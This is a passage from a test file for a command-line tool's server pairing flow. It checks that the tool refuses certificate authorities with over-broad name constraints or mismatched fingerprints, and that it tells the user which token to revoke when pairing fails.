    expect(lost.stdout).toMatch(/✗ 127\.0\.0\.1:\d+ said the pairing was approved, but sent no token Fieldbook can use\. Nothing was stored\.\n {5}The server may have made a token for this computer that nobody holds: revoke the token named "laptop" in the Outcrop console \(Tokens\)/)
    expect(lost.stderr).toBe('')
    // An answer no Outcrop server sends, while waiting: said, with what to revoke if it was approved meanwhile.
    collect = () => ({ status: 500, body: {} })
    const odd = await setup(['--server', url, '--pair', '--yes'])
    expect(odd.code).toBe(13)
    expect(odd.stdout).toContain('Waiting for the approval stopped:')
  })

  it('takes no authority by the word of pairing alone whose name constraints reach beyond the server, though its fingerprint is the one pairing gave', async () => {
    served = 'tld.pem'
    const { X509Certificate, createHash: hash } = await import('node:crypto')
    const fingerprint = hash('sha256').update(new X509Certificate(readFileSync(join(root, 'tld.pem'))).raw).digest('hex').toUpperCase().replace(/(..)(?!$)/g, '$1:')
    ask = () => asked
    collect = () => ({ status: 200, body: { status: 'approved', token: 'lls_TESTTEST_0123456789abcdefghijklmnopqrstuv', name: 'laptop', scopes: ['inference'], networks: ['127.0.0.1/32'], https: { url: 'https://localhost:1', port: 1, ca: '/v1/outcrop/ca.crt', ca_sha256: fingerprint } } })
    // By its name, so that the constraints are judged against a name.
    const wide = await setup(['--server', url.replace('127.0.0.1', 'localhost'), '--pair', '--yes'])
    served = 'ca.pem'
    expect(wide.code).toBe(13)
    expect(wide.stdout).toContain("has the fingerprint pairing gave, but it is not limited to this server's names: it can sign for any site.")
    expect(wide.stdout).toContain('There is no terminal to compare it on.')
    expect(wide.stdout).not.toContain('✓ HTTPS:')
    expect(existsSync(paths().configJson)).toBe(false)
  })

  it("keeps the token and the fingerprint pairing gave when the server's authority is another, says so, and checks the next run against it", async () => {
    ask = () => asked
    collect = () => ({ status: 200, body: { status: 'approved', token: 'lls_TESTTEST_0123456789abcdefghijklmnopqrstuv', name: 'laptop', scopes: ['inference'], networks: ['127.0.0.1/32'], https: { url: 'https://127.0.0.1:1', port: 1, ca: '/v1/outcrop/ca.crt', ca_sha256: OTHER } } })
    const mismatch = await setup(['--server', url, '--pair', '--yes'])
    expect(mismatch.code).toBe(13)
    expect(mismatch.stdout).toContain(`and ${OTHER} was expected.`)
    expect(mismatch.stdout).toMatch(/it stored only the token pairing gave \(in .*\.credentials\.yaml\), with the fingerprint pairing gave, which the next run checks the server's authority against\./)
    expect(mismatch.stdout).not.toContain('wrote nothing')
    expect(readFileSync(join(paths().dataDir, 'token-ca'), 'utf8')).toBe(`${OTHER}\n`)
    expect(existsSync(paths().configJson)).toBe(false)
    // The next run checks the authority against the fingerprint kept with the token, and refuses it again.
    const again = await setup(['--server', url, '--yes'])
    expect(again.code).toBe(12)
    expect(again.stdout).toContain('is not the one the fingerprint pairing gave names')
    expect(again.stdout).toContain('with --pair (to pair again)')
  })
})
